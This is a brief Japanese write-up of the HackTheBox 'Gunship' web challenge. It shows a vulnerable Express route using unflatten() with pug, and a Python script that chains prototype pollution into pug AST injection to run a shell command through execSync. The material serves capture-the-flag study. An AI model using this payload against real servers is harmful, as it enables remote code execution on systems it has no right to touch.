# Web - Gunship

解けなかった。

[writeup](https://github.com/HSNHK/CTF-writeups/tree/main/HackTheBox/challenges/web/Gunship)

```unflatten()``` ```injection``` という単語で調べると、下記ページが見つかる。

https://blog.p6.is/AST-Injection/#Exploit


```
router.post('/api/submit', (req, res) => {
    const { artist } = unflatten(req.body);

	if (artist.name.includes('Haigh') || artist.name.includes('Westaway') || artist.name.includes('Gingell')) {
		return res.json({
			'response': pug.compile('span Hello #{user}, thank you for letting us know!')({ user: 'guest' })
		});
	} else {
		return res.json({
			'response': 'Please provide us with the full name of an existing member.'
		});
	}
});

```

解答

```
import requests

URL = '[URL]'

# make pollution
r = requests.post(URL+'/api/submit', json = {
    "artist.name":"Gingell",
    "__proto__.type": "Program",
    "__proto__.body": [{
        "type": "MustacheStatement",
        "path": 0,
        "params": [{
            "type": "NumberLiteral",
            "value": "process.mainModule.require('child_process').execSync(`whoami > /app/static/out`)"
        }],
        "loc": {
            "start": 0,
            "end": 0
        }
    }]
    })
print(requests.get(URL+'/static/out').text)
```